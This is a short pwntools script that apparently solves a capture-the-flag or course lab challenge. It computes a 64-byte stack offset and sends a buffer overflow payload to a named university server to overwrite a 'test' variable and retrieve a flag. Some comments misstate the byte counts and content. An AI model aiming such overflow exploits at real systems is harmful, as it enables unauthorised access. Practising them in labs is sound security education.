from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25152

# Connect to the server
conn = remote(SERVER, PORT)

# Address information from pwndbg
buffer_addr = 0xffffc58c
test_addr = 0xffffc5cc

# Calculate the offset between buffer and test variable
offset = test_addr - buffer_addr
print(f"Buffer address: {hex(buffer_addr)}")
print(f"Test address: {hex(test_addr)}")
print(f"Offset (bytes to fill): {offset}")

# Create payload
# Fill the buffer up to the test variable
payload = b'A' * offset # The b before the string creates a bytes literal in Python 3: b'A' * 128 creates 128 bytes with value 0x41 (ASCII 'A')

# Overwrite 'test' with a non-zero value (4 bytes for 32-bit int)
payload += b"\x64\x63\x62\x61" # it's 0x61626364 in reverse because it uses little-endian

print(f"\nPayload length: {len(payload)} bytes")
print(f"Payload: {payload}")
print(f"\nPayload breakdown:")
print(f"  - {offset} bytes of 'A' to fill buffer")
print(f"  - 4 bytes of 'B' to overwrite test variable")

# Send the payload
conn.sendline(payload)

# Receive the flag
print(conn.recvall())